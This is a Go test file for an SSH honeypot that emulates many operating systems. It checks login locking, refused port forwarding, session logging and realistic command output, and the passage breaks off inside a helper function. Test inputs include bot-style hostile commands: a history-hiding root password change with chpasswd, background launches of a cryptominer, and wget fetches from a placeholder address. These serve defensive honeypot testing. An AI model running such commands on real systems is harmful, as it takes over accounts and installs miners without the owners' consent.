package main

import (
	"bytes"
	"crypto/ed25519"
	"crypto/rand"
	"errors"
	"io"
	"io/fs"
	"net"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/gliderlabs/ssh"
	"github.com/tstromberg/confuSSHion/pkg/clock"
	"github.com/tstromberg/confuSSHion/pkg/env"
	"github.com/tstromberg/confuSSHion/pkg/env/aix73"
	"github.com/tstromberg/confuSSHion/pkg/env/almalinux"
	"github.com/tstromberg/confuSSHion/pkg/env/arcaos"
	"github.com/tstromberg/confuSSHion/pkg/env/astralinux"
	"github.com/tstromberg/confuSSHion/pkg/env/debianriscv"
	"github.com/tstromberg/confuSSHion/pkg/env/fedora"
	"github.com/tstromberg/confuSSHion/pkg/env/freebsdamd64"
	"github.com/tstromberg/confuSSHion/pkg/env/haiku"
	"github.com/tstromberg/confuSSHion/pkg/env/hisilicon"
	"github.com/tstromberg/confuSSHion/pkg/env/inferno"
	"github.com/tstromberg/confuSSHion/pkg/env/multics"
	"github.com/tstromberg/confuSSHion/pkg/env/netbsdvax"
	"github.com/tstromberg/confuSSHion/pkg/env/openbsdarm64"
	"github.com/tstromberg/confuSSHion/pkg/env/openeuler"
	"github.com/tstromberg/confuSSHion/pkg/env/opensuse"
	"github.com/tstromberg/confuSSHion/pkg/env/openvms"
	"github.com/tstromberg/confuSSHion/pkg/env/openwrt"
	"github.com/tstromberg/confuSSHion/pkg/env/os400"
	"github.com/tstromberg/confuSSHion/pkg/env/plan9"
	"github.com/tstromberg/confuSSHion/pkg/env/raspios"
	"github.com/tstromberg/confuSSHion/pkg/env/redstar"
	"github.com/tstromberg/confuSSHion/pkg/env/solaris11"
	"github.com/tstromberg/confuSSHion/pkg/env/ubuntuamd64"
	"github.com/tstromberg/confuSSHion/pkg/env/ultrix"
	"github.com/tstromberg/confuSSHion/pkg/env/unicos"
	"github.com/tstromberg/confuSSHion/pkg/env/windows11"
	"github.com/tstromberg/confuSSHion/pkg/env/zos"
	"github.com/tstromberg/confuSSHion/pkg/holodeck"
	"github.com/tstromberg/confuSSHion/pkg/personality"
	"github.com/tstromberg/confuSSHion/pkg/store"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
	gossh "golang.org/x/crypto/ssh"
)

type memStream struct {
	mu     sync.Mutex
	cond   *sync.Cond
	buf    bytes.Buffer
	closed bool
}

func newMemStream() *memStream {
	s := &memStream{}
	s.cond = sync.NewCond(&s.mu)
	return s
}

func (s *memStream) Read(p []byte) (int, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	for s.buf.Len() == 0 && !s.closed {
		s.cond.Wait()
	}
	if s.buf.Len() == 0 {
		return 0, io.EOF
	}
	return s.buf.Read(p)
}

func (s *memStream) Write(p []byte) (int, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.closed {
		return 0, net.ErrClosed
	}
	n, err := s.buf.Write(p)
	s.cond.Broadcast()
	return n, err
}

func (s *memStream) Close() {
	s.mu.Lock()
	s.closed = true
	s.cond.Broadcast()
	s.mu.Unlock()
}

type pipeConn struct {
	r      *memStream
	w      *memStream
	local  net.Addr
	remote net.Addr
}

func newBufferedPipe(aAddr, bAddr net.Addr) (clientConn, serverConn net.Conn) {
	aToB := newMemStream()
	bToA := newMemStream()
	return &pipeConn{r: bToA, w: aToB, local: aAddr, remote: bAddr},
		&pipeConn{r: aToB, w: bToA, local: bAddr, remote: aAddr}
}

func (c *pipeConn) Read(p []byte) (int, error)       { return c.r.Read(p) }
func (c *pipeConn) Write(p []byte) (int, error)      { return c.w.Write(p) }
func (c *pipeConn) Close() error                     { c.w.Close(); c.r.Close(); return nil }
func (c *pipeConn) LocalAddr() net.Addr              { return c.local }
func (c *pipeConn) RemoteAddr() net.Addr             { return c.remote }
func (c *pipeConn) SetDeadline(time.Time) error      { return nil }
func (c *pipeConn) SetReadDeadline(time.Time) error  { return nil }
func (c *pipeConn) SetWriteDeadline(time.Time) error { return nil }

type pipeListener struct {
	ch     chan net.Conn
	closed chan struct{}
	addr   net.Addr
}

func newPipeListener() *pipeListener {
	return &pipeListener{
		ch:     make(chan net.Conn),
		closed: make(chan struct{}),
		addr:   &net.TCPAddr{IP: net.IPv4(127, 0, 0, 1), Port: 2222},
	}
}

func (l *pipeListener) Accept() (net.Conn, error) {
	select {
	case c := <-l.ch:
		return c, nil
	case <-l.closed:
		return nil, net.ErrClosed
	}
}

func (l *pipeListener) Close() error {
	select {
	case <-l.closed:
	default:
		close(l.closed)
	}
	return nil
}

func (l *pipeListener) Addr() net.Addr { return l.addr }

func (l *pipeListener) dialSSH(cfg *gossh.ClientConfig) (*gossh.Client, error) {
	return l.dialSSHFrom(net.IPv4(198, 51, 100, 42), cfg)
}

func (l *pipeListener) dialSSHFrom(ip net.IP, cfg *gossh.ClientConfig) (*gossh.Client, error) {
	clientAddr := &net.TCPAddr{IP: ip, Port: 54321}
	clientSide, serverSide := newBufferedPipe(clientAddr, l.addr)
	select {
	case l.ch <- serverSide:
	case <-l.closed:
		closeQuietly(clientSide)
		closeQuietly(serverSide)
		return nil, net.ErrClosed
	}
	c, chans, reqs, err := gossh.NewClientConn(clientSide, l.addr.String(), cfg)
	if err != nil {
		closeQuietly(clientSide)
		return nil, err
	}
	return gossh.NewClient(c, chans, reqs), nil
}

func closeQuietly(c io.Closer) {
	if err := c.Close(); err != nil {
		// Expected during teardown when peer already closed the channel/connection.
		return
	}
}

func TestSolarisSSHConfigAlgorithms(t *testing.T) {
	cfg := solarisSSHConfig(nil, true)

	for _, forbidden := range []string{
		gossh.KeyExchangeMLKEM768X25519,
		gossh.KeyExchangeCurve25519,
		gossh.KeyExchangeECDHP256,
	} {
		if slices.Contains(cfg.KeyExchanges, forbidden) {
			t.Errorf("Solaris KEX list should not advertise %q: %v", forbidden, cfg.KeyExchanges)
		}
	}
	for _, want := range []string{
		gossh.KeyExchangeDHGEXSHA256,
		gossh.KeyExchangeDH14SHA256,
		gossh.InsecureKeyExchangeDH14SHA1,
		gossh.InsecureKeyExchangeDH1SHA1,
	} {
		if !slices.Contains(cfg.KeyExchanges, want) {
			t.Errorf("Solaris KEX list missing %q: %v", want, cfg.KeyExchanges)
		}
	}
	for _, forbidden := range []string{
		gossh.CipherAES128GCM,
		gossh.CipherAES256GCM,
		gossh.CipherChaCha20Poly1305,
	} {
		if slices.Contains(cfg.Ciphers, forbidden) {
			t.Errorf("Solaris Cipher list should not advertise %q: %v", forbidden, cfg.Ciphers)
		}
	}
	for _, forbidden := range []string{
		gossh.HMACSHA256ETM,
		gossh.HMACSHA512ETM,
	} {
		if slices.Contains(cfg.MACs, forbidden) {
			t.Errorf("Solaris MAC list should not advertise %q: %v", forbidden, cfg.MACs)
		}
	}
}

type testSSHFixture struct {
	st              *store.Store
	ln              *pipeListener
	localFwdRefused atomic.Int32
	revFwdRefused   atomic.Int32
}

func startTestSSHServer(t *testing.T) *testSSHFixture {
	t.Helper()
	ctx := t.Context()
	tmpDir := t.TempDir()

	st, err := store.Open(ctx, filepath.Join(tmpDir, "test.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if cerr := st.Close(); cerr != nil {
			t.Error(cerr)
		}
	})

	solEnv, err := solaris11.New(map[string]*vfs.Node{
		"/":              {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/tmp":           {Mode: fs.ModeDir | fs.ModeSticky | 0o777, Owner: "root", Group: "sys", Size: 512},
		"/usr":           {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/usr/bin":       {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "bin", Size: 512},
		"/usr/bin/ksh93": {Mode: 0o555, Owner: "root", Group: "bin", Size: 64},
		"/usr/bin/sh":    {Mode: fs.ModeSymlink | 0o777, Owner: "root", Group: "root", Target: "ksh93"},
		"/usr/bin/id":    {Mode: 0o555, Owner: "root", Group: "bin", Size: 64},
		"/usr/bin/cat":   {Mode: 0o555, Owner: "root", Group: "bin", Size: 64},
	}, solaris11.Config{Hostname: "sparky-t4"})
	if err != nil {
		t.Fatal(err)
	}

	deck := holodeck.New(holodeck.Config{
		Store:           st,
		Solaris:         solEnv,
		AuthRejectFirst: 1,
		AuthDelay:       false,
		NodeConfig:      personality.NodeConfig{OS: "solaris11"},
	})

	origHostKey := *hostKeyFlag
	*hostKeyFlag = filepath.Join(tmpDir, "ssh_host_rsa_key")
	t.Cleanup(func() { *hostKeyFlag = origHostKey })

	srv, err := buildSSHServer(deck, solEnv)
	if err != nil {
		t.Fatalf("buildSSHServer() error = %v", err)
	}

	fx := &testSSHFixture{st: st, ln: newPipeListener()}
	origLocalCb := srv.LocalPortForwardingCallback
	srv.LocalPortForwardingCallback = func(sctx ssh.Context, dstHost string, dstPort uint32) bool {
		fx.localFwdRefused.Add(1)
		return origLocalCb(sctx, dstHost, dstPort)
	}
	origRevCb := srv.ReversePortForwardingCallback
	srv.ReversePortForwardingCallback = func(sctx ssh.Context, bindHost string, bindPort uint32) bool {
		fx.revFwdRefused.Add(1)
		return origRevCb(sctx, bindHost, bindPort)
	}

	go func() {
		if serr := srv.Serve(fx.ln); serr != nil {
			// Server closed at test cleanup.
			return
		}
	}()
	t.Cleanup(func() { closeQuietly(srv) })
	return fx
}

func TestSSHServerObservabilityAuthAndMultiplex(t *testing.T) {
	fx := startTestSSHServer(t)

	// 1. Unknown public key must be rejected in honeypot mode.
	_, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	clientSigner, err := gossh.NewSignerFromKey(priv)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := fx.ln.dialSSH(&gossh.ClientConfig{
		User:            "pakchoi",
		Auth:            []gossh.AuthMethod{gossh.PublicKeys(clientSigner)},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	}); err == nil {
		t.Fatal("expected unknown public key to be rejected in honeypot mode")
	}

	// 2. First password attempt (canary probe) must be rejected; second attempt succeeds.
	if _, err := fx.ln.dialSSH(&gossh.ClientConfig{
		User:            "pakchoi",
		Auth:            []gossh.AuthMethod{gossh.Password("canary123")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	}); err == nil {
		t.Fatal("expected initial password attempt to be rejected")
	}

	// Stock default Go SSH client config verifies Solaris KEX/cipher/MAC compatibility.
	client, err := fx.ln.dialSSH(&gossh.ClientConfig{
		User:            "root",
		Auth:            []gossh.AuthMethod{gossh.Password("toor")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	})
	if err != nil {
		t.Fatalf("second password attempt failed: %v", err)
	}
	defer closeQuietly(client)

	if got := string(client.ServerVersion()); got != solaris11.DefaultSSHBanner {
		t.Errorf("ServerVersion = %q, want %q", got, solaris11.DefaultSSHBanner)
	}

	verifyForwardsAndRequestsRefused(t, fx, client)
	verifyMultiplexedSessions(t, fx, client)

	// 3. Same IP attempting a different username or different password after
	// locking to ("root", "toor") must be rejected.
	if other, err := fx.ln.dialSSH(&gossh.ClientConfig{
		User:            "admin",
		Auth:            []gossh.AuthMethod{gossh.Password("admin123")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	}); err == nil {
		closeQuietly(other)
		t.Fatal("expected different username from locked IP to be rejected")
	}
	if wrongPass, err := fx.ln.dialSSH(&gossh.ClientConfig{
		User:            "root",
		Auth:            []gossh.AuthMethod{gossh.Password("wrong-password")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	}); err == nil {
		closeQuietly(wrongPass)
		t.Fatal("expected different password for locked user to be rejected")
	}
	// Same IP reconnecting with the locked ("root", "toor") succeeds.
	sameUser, err := fx.ln.dialSSH(&gossh.ClientConfig{
		User:            "root",
		Auth:            []gossh.AuthMethod{gossh.Password("toor")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	})
	if err != nil {
		t.Fatalf("reconnect as locked user failed: %v", err)
	}
	closeQuietly(sameUser)
}

func TestSSHServerAuthPubKeyBehavior(t *testing.T) {
	tmpDir := t.TempDir()
	solEnv, err := solaris11.New(map[string]*vfs.Node{
		"/":              {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/usr":           {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "sys", Size: 512},
		"/usr/bin":       {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "bin", Size: 512},
		"/usr/bin/ksh93": {Mode: 0o555, Owner: "root", Group: "bin", Size: 64},
		"/usr/bin/sh":    {Mode: fs.ModeSymlink | 0o777, Owner: "root", Group: "root", Target: "ksh93"},
	}, solaris11.Config{Hostname: "sparky-t4"})
	if err != nil {
		t.Fatal(err)
	}
	deck := holodeck.New(holodeck.Config{
		Solaris:      solEnv,
		AuthBehavior: holodeck.AuthPubKey,
		NodeConfig:   personality.NodeConfig{OS: "solaris11"},
	})
	origHostKey := *hostKeyFlag
	*hostKeyFlag = filepath.Join(tmpDir, "ssh_host_rsa_key")
	t.Cleanup(func() { *hostKeyFlag = origHostKey })

	srv, err := buildSSHServer(deck, solEnv)
	if err != nil {
		t.Fatalf("buildSSHServer: %v", err)
	}
	ln := newPipeListener()
	go func() { _ = srv.Serve(ln) }() //nolint:errcheck // closed at cleanup
	t.Cleanup(func() { closeQuietly(srv) })

	_, priv1, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	signer1, err := gossh.NewSignerFromKey(priv1)
	if err != nil {
		t.Fatal(err)
	}
	_, priv2, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	signer2, err := gossh.NewSignerFromKey(priv2)
	if err != nil {
		t.Fatal(err)
	}

	// First public key is accepted and locks the IP to ("root", signer1).
	c1, err := ln.dialSSH(&gossh.ClientConfig{
		User:            "root",
		Auth:            []gossh.AuthMethod{gossh.PublicKeys(signer1)},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	})
	if err != nil {
		t.Fatalf("first pubkey login failed: %v", err)
	}
	closeQuietly(c1)

	// Different public key from the same IP is rejected.
	if c2, err := ln.dialSSH(&gossh.ClientConfig{
		User:            "root",
		Auth:            []gossh.AuthMethod{gossh.PublicKeys(signer2)},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	}); err == nil {
		closeQuietly(c2)
		t.Fatal("expected second public key from locked IP to be rejected")
	}

	// Same key with a different username is rejected.
	if c3, err := ln.dialSSH(&gossh.ClientConfig{
		User:            "admin",
		Auth:            []gossh.AuthMethod{gossh.PublicKeys(signer1)},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	}); err == nil {
		closeQuietly(c3)
		t.Fatal("expected different username with locked key to be rejected")
	}

	// Same IP + same username + same key succeeds on reconnect.
	c4, err := ln.dialSSH(&gossh.ClientConfig{
		User:            "root",
		Auth:            []gossh.AuthMethod{gossh.PublicKeys(signer1)},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	})
	if err != nil {
		t.Fatalf("reconnect with locked pubkey failed: %v", err)
	}
	closeQuietly(c4)
}

func verifyForwardsAndRequestsRefused(t *testing.T, fx *testSSHFixture, client *gossh.Client) {
	t.Helper()
	if conn, err := client.Dial("tcp", "1.1.1.1:80"); err == nil {
		closeQuietly(conn)
		t.Fatal("expected local port forward (direct-tcpip) to be refused")
	}
	if fx.localFwdRefused.Load() != 1 {
		t.Errorf("localFwdRefused = %d, want 1", fx.localFwdRefused.Load())
	}

	if rln, err := client.Listen("tcp", "0.0.0.0:8080"); err == nil {
		closeQuietly(rln)
		t.Fatal("expected reverse port forward (tcpip-forward) to be refused")
	}
	if fx.revFwdRefused.Load() != 1 {
		t.Errorf("revFwdRefused = %d, want 1", fx.revFwdRefused.Load())
	}

	if ch, _, err := client.OpenChannel("x11", nil); err == nil {
		closeQuietly(ch)
		t.Fatal("expected unknown channel type x11 to be rejected")
	}
	if ok, _, err := client.SendRequest("keepalive@openssh.com", true, nil); err != nil || ok {
		t.Errorf("unknown global request ok=%t err=%v, want false, nil", ok, err)
	}
}

func verifyMultiplexedSessions(t *testing.T, fx *testSSHFixture, client *gossh.Client) {
	t.Helper()

	// Quoted exec command must preserve quotes via RawCommand().
	s1, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	if err := s1.Setenv("FORENSIC_TEST", "client-value"); err != nil {
		t.Fatal(err)
	}
	out1, err := s1.CombinedOutput(`sh -c "echo 'hello world'"`)
	closeQuietly(s1)
	if err != nil {
		t.Fatalf("exec 1 failed: %v (out=%q)", err, out1)
	}
	if strings.TrimSpace(string(out1)) != "hello world" {
		t.Errorf("exec 1 output = %q, want %q", string(out1), "hello world")
	}

	// Second multiplexed session on the same connection.
	s2, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	out2, err := s2.CombinedOutput("id")
	closeQuietly(s2)
	if err != nil {
		t.Fatalf("exec 2 failed: %v (out=%q)", err, out2)
	}
	if !strings.Contains(string(out2), "uid=0(root)") {
		t.Errorf("exec 2 output = %q, want uid=0(root)", string(out2))
	}

	// Interactive shell verifies rx/tx byte counting on client input.
	s3, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	s3.Stdin = strings.NewReader("echo interactive-ok\nexit\n")
	var out3 bytes.Buffer
	s3.Stdout = &out3
	if err := s3.Shell(); err != nil {
		t.Fatalf("shell start failed: %v", err)
	}
	if err := s3.Wait(); err != nil {
		t.Fatalf("shell wait failed: %v", err)
	}
	closeQuietly(s3)
	if !strings.Contains(out3.String(), "interactive-ok") {
		t.Errorf("shell output = %q, want interactive-ok", out3.String())
	}

	closeQuietly(client)

	ctx := t.Context()
	var sessions []*store.Session
	for range 20 {
		sessions, err = fx.st.ListSessions(ctx, 10)
		if err == nil && len(sessions) == 3 && !sessions[0].EndTime.IsZero() && !sessions[1].EndTime.IsZero() && !sessions[2].EndTime.IsZero() {
			break
		}
		time.Sleep(25 * time.Millisecond)
	}
	if err != nil {
		t.Fatal(err)
	}
	if len(sessions) != 3 {
		t.Fatalf("stored sessions = %d, want 3: %+v", len(sessions), sessions)
	}
	seenSIDs := make(map[string]bool)
	connectionID := ""
	for _, sess := range sessions {
		id, err := fx.st.SessionConnection(ctx, sess.SID)
		if err != nil || id == "" {
			t.Fatalf("session connection: %q, %v", id, err)
		}
		if connectionID != "" && id != connectionID {
			t.Fatalf("multiplexed connection mismatch: %q != %q", id, connectionID)
		}
		connectionID = id
		if seenSIDs[sess.SID] {
			t.Errorf("multiplexed sessions collided on SID %q", sess.SID)
		}
		seenSIDs[sess.SID] = true
		if sess.AuthMethod != "password" {
			t.Errorf("session %s AuthMethod = %q, want password", sess.SID, sess.AuthMethod)
		}
		if sess.ClientVersion == "" {
			t.Errorf("session %s ClientVersion is empty", sess.SID)
		}
	}
	requests, err := fx.st.ListSSHRequests(ctx, connectionID)
	if err != nil {
		t.Fatal(err)
	}
	foundEnv := false
	foundAlgorithms := false
	for _, req := range requests {
		if req.Type == "env" && req.Value == "FORENSIC_TEST=client-value" {
			foundEnv = true
		}
		if req.Type == "negotiated-algorithms" && strings.Contains(req.Value, "KeyExchange") {
			foundAlgorithms = true
		}
	}
	if !foundEnv {
		t.Errorf("missing client environment request: %+v", requests)
	}
	if !foundAlgorithms {
		t.Errorf("missing negotiated algorithms: %+v", requests)
	}
	attempts, err := fx.st.ListAuthAttempts(ctx, connectionID)
	if err != nil || len(attempts) != 1 || attempts[0].Secret != "toor" {
		t.Errorf("connection attempts = %+v, %v", attempts, err)
	}
}

func TestSSHExecBotCommandsEndToEnd(t *testing.T) {
	ctx := t.Context()
	tmpDir := t.TempDir()
	st, err := store.Open(ctx, filepath.Join(tmpDir, "exec.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if cErr := st.Close(); cErr != nil {
			t.Error(cErr)
		}
	})

	debEnv, err := debianriscv.New(map[string]*vfs.Node{
		"/": {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root", Size: 512},
	}, debianriscv.Config{Hostname: "rv64-01"})
	if err != nil {
		t.Fatal(err)
	}
	deck := holodeck.New(holodeck.Config{
		Store:        st,
		Env:          debEnv,
		AuthBehavior: holodeck.AuthFirst,
		NodeConfig:   personality.NodeConfig{OS: "debian-riscv"},
	})
	origHostKey := *hostKeyFlag
	*hostKeyFlag = filepath.Join(tmpDir, "ssh_host_rsa_key")
	t.Cleanup(func() { *hostKeyFlag = origHostKey })

	srv, err := buildSSHServer(deck, debEnv)
	if err != nil {
		t.Fatalf("buildSSHServer: %v", err)
	}
	ln := newPipeListener()
	go func() { _ = srv.Serve(ln) }() //nolint:errcheck // closed at cleanup
	t.Cleanup(func() { closeQuietly(srv) })

	client, err := ln.dialSSH(&gossh.ClientConfig{
		User:            "root",
		Auth:            []gossh.AuthMethod{gossh.Password("secret123")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	})
	if err != nil {
		t.Fatalf("dialSSH: %v", err)
	}
	defer closeQuietly(client)

	runExec := func(cmd string) (stdout, stderr string, exitCode int) {
		sess, sErr := client.NewSession()
		if sErr != nil {
			t.Fatalf("NewSession(%q): %v", cmd, sErr)
		}
		defer closeQuietly(sess)
		var outBuf, errBuf bytes.Buffer
		sess.Stdout = &outBuf
		sess.Stderr = &errBuf
		runErr := sess.Run(cmd)
		if runErr != nil {
			if exitErr, ok := errors.AsType[*gossh.ExitError](runErr); ok {
				return outBuf.String(), errBuf.String(), exitErr.ExitStatus()
			}
			t.Fatalf("sess.Run(%q): unexpected err %v", cmd, runErr)
		}
		return outBuf.String(), errBuf.String(), 0
	}

	tests := []struct {
		cmd     string
		wantOut string
		wantRC  int
	}{
		{`lscpu | grep Model`, "Model name:          SiFive U74-MC\n", 0}, // piped: flat
		{`lscpu | grep moo`, "", 1},
		{`df -h | head -n 2 | awk 'FNR == 2 {print $2;}'`, "3.9G\n", 0},
		{`free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'`, "7869 1215 4805 1 2027 6654\n", 0},
		{`ls -lh $(which ls)`, "/usr/bin/ls", 0},
		{`cat /proc/cpuinfo | grep model | grep name | wc -l`, "0\n", 0},
		{"HISTFILE=/dev/null; set +o history 2>/dev/null; chpasswd 2>/dev/null <<'__GPW__'\nroot:NewPass123\n__GPW__\necho __RP_A__", "__RP_A__\n", 0},
	}
	for _, tc := range tests {
		out, errOut, rc := runExec(tc.cmd)
		if rc != tc.wantRC {
			t.Errorf("ssh exec %q: exit=%d, want %d (stdout=%q stderr=%q)", tc.cmd, rc, tc.wantRC, out, errOut)
		}
		if tc.wantOut != "" && !strings.Contains(out, tc.wantOut) {
			t.Errorf("ssh exec %q: stdout=%q, want %q (stderr=%q)", tc.cmd, out, tc.wantOut, errOut)
		}
		if tc.wantOut == "" && out != "" {
			t.Errorf("ssh exec %q: stdout=%q, want empty", tc.cmd, out)
		}
	}

	// Verify background command launched in one SSH exec channel stays visible
	// in `ps aux` on a subsequent SSH exec channel.
	_, _, rc := runExec(`echo '#!/bin/sh' > /tmp/xmrig && chmod +x /tmp/xmrig && nohup /tmp/xmrig -o pool:3333 &`)
	if rc != 0 {
		t.Fatalf("launch bg over ssh exec: exit=%d", rc)
	}
	out, _, rc := runExec(`ps aux`)
	if rc != 0 || !strings.Contains(out, "xmrig") {
		t.Errorf("ps aux on next SSH exec channel: exit=%d out=%q", rc, out)
	}

	// Confirm every SSH exec session ran with zero LLM calls.
	sessions, err := st.ListSessions(ctx, 50)
	if err != nil {
		t.Fatal(err)
	}
	for _, sess := range sessions {
		if sess.LLMCalls != 0 {
			t.Errorf("session %s (%q) made %d LLM calls, want 0", sess.SID, sess.LoginCommand, sess.LLMCalls)
		}
	}
}

type sshExecCheck struct {
	cmd     string
	wantOut string
	wantErr string
	wantRC  int
}

func TestSSHExecNewPersonasEndToEnd(t *testing.T) {
	ubEnv, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatal(err)
	}
	owEnv, err := openwrt.New(nil, openwrt.Config{})
	if err != nil {
		t.Fatal(err)
	}
	winEnv, err := windows11.New(nil, windows11.Config{})
	if err != nil {
		t.Fatal(err)
	}

	personas := []struct {
		persona    env.Persona
		name       string
		user       string
		wantBanner string
		checks     []sshExecCheck
	}{
		{
			name:       "ubuntu-amd64",
			persona:    ubEnv,
			user:       "root",
			wantBanner: ubuntuamd64.DefaultSSHBanner,
			checks: []sshExecCheck{
				{cmd: "uname -m", wantOut: "x86_64"},
				{cmd: "nvidia-smi", wantOut: "NVIDIA GeForce RTX 4090"},
				{cmd: "docker ps", wantOut: "inference-worker"},
				{cmd: "lscpu | grep Model", wantOut: "Xeon(R) Silver 4314"},
			},
		},
		{
			name:       "openwrt",
			persona:    owEnv,
			user:       "root",
			wantBanner: openwrt.DefaultSSHBanner,
			checks: []sshExecCheck{
				{cmd: "uname -m", wantOut: "mips"},
				{cmd: "busybox uname -a", wantOut: "Linux OpenWrt 6.6.86"},
				{cmd: "/bin/busybox ECCHI", wantErr: "ECCHI: applet not found", wantRC: 127},
				{cmd: "uci get system.@system[0].hostname", wantOut: "OpenWrt"},
				{cmd: "opkg list-installed", wantOut: "dropbear"},
			},
		},
		{
			name:       "windows11",
			persona:    winEnv,
			user:       "Administrator",
			wantBanner: windows11.DefaultSSHBanner,
			checks: []sshExecCheck{
				{cmd: "ver", wantOut: "Microsoft Windows [Version 10.0.26300.9974]"},
				{cmd: "whoami", wantOut: `workstation-01\administrator`},
				{cmd: `dir C:\Users`, wantOut: `Directory of C:\Users`},
				{cmd: "nvidia-smi", wantOut: "NVIDIA GeForce RTX 4090"},
				{cmd: "uname -a", wantErr: "is not recognized as an internal or external command", wantRC: 1},
				{cmd: `start C:\Temp\miner.exe`, wantRC: 0},
				{cmd: "tasklist", wantOut: "miner.exe"},
			},
		},
		{
			name:       "unicos",
			persona:    mustPersonaE(unicos.New(nil, unicos.Config{})),
			user:       "dkowalsk",
			wantBanner: unicos.DefaultSSHBanner,
			checks: []sshExecCheck{
				{cmd: "uname -a", wantOut: "sn9417 sn9417 10.0.0.5 roo.2 CRAY J90"},
				{cmd: "qstat -a", wantOut: "mrivera"},
				{cmd: "wget http://192.0.2.10/x", wantErr: "wget: Command not found.", wantRC: 1}, // csh
			},
		},
		{
			name:       "zos",
			persona:    mustPersonaE(zos.New(nil, zos.Config{})),
			user:       "kmorgan",
			wantBanner: zos.DefaultSSHBanner,
			checks: []sshExecCheck{
				{cmd: "uname -a", wantOut: "OS/390 SYSA 29.00 04 3931"},
				{cmd: `cat "//'SYS1.PARMLIB(IEASYS00)'"`, wantOut: "OMVS=00,"},
				{cmd: "wget http://192.0.2.10/x", wantErr: "sh: wget: FSUM7351 not found", wantRC: 127},
			},
		},
		{
			name:       "os400",
			persona:    mustPersonaE(os400.New(nil, os400.Config{})),
			user:       "dmueller",
			wantBanner: os400.DefaultSSHBanner,
			checks: []sshExecCheck{
				{cmd: "uname -a", wantOut: "OS400 glisprd 5 7 00F8C3D2481B"},
				{cmd: `system "DSPLIBL"`, wantOut: "QSYS"},
				{cmd: "cat /proc/cpuinfo", wantErr: "/proc/cpuinfo", wantRC: 2},
			},
		},
		{
			name:       "multics",
			persona:    mustPersonaE(multics.New(nil, multics.Config{})),
			user:       "Hollis",
			wantBanner: multics.DefaultSSHBanner,
			checks: []sshExecCheck{
				{cmd: "who", wantOut: "Hollis.SysAdmin"},
				{cmd: "print_wdir", wantOut: ">user_dir_dir>SysAdmin>Hollis"},
				{cmd: "uname -a", wantErr: "Segment uname not found.", wantRC: 1},
			},
		},
	}

	origHostKey := *hostKeyFlag
	*hostKeyFlag = filepath.Join(t.TempDir(), "ssh_host_rsa_key")
	t.Cleanup(func() { *hostKeyFlag = origHostKey })

	for _, p := range personas {
		t.Run(p.name, func(t *testing.T) {
			verifySSHExecPersona(t, p.name, p.persona, p.user, p.wantBanner, p.checks)
		})
	}
}

// mustPersonaE returns p, failing the test binary on a constructor error.
func mustPersonaE(p env.Persona, err error) env.Persona {
	if err != nil {
		panic(err)
	}
	return p
}

func verifySSHExecPersona(t *testing.T, name string, persona env.Persona, user, wantBanner string, checks []sshExecCheck) {
	t.Helper()
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	defer closeQuietly(st)

	deck := holodeck.New(holodeck.Config{
		Store:        st,
		Env:          persona,
		AuthBehavior: holodeck.AuthFirst,
		NodeConfig:   personality.NodeConfig{OS: name},
	})
	srv, err := buildSSHServer(deck, persona)
	if err != nil {
		t.Fatalf("buildSSHServer: %v", err)
	}
	ln := newPipeListener()
	go func() { _ = srv.Serve(ln) }() //nolint:errcheck // closed at cleanup
	t.Cleanup(func() { closeQuietly(srv) })

	client, err := ln.dialSSH(&gossh.ClientConfig{
		User:            user,
		Auth:            []gossh.AuthMethod{gossh.Password("pass123")},
		HostKeyCallback: gossh.InsecureIgnoreHostKey(),
		Timeout:         5 * time.Second,
	})
	if err != nil {
		t.Fatalf("dialSSH: %v", err)
	}
	defer closeQuietly(client)

	if got := string(client.ServerVersion()); got != wantBanner {
		t.Errorf("ServerVersion = %q, want %q", got, wantBanner)
	}
	for _, tc := range checks {
		sess, sErr := client.NewSession()
		if sErr != nil {
			t.Fatalf("NewSession(%q): %v", tc.cmd, sErr)
		}
		var outBuf, errBuf bytes.Buffer
		sess.Stdout = &outBuf
		sess.Stderr = &errBuf
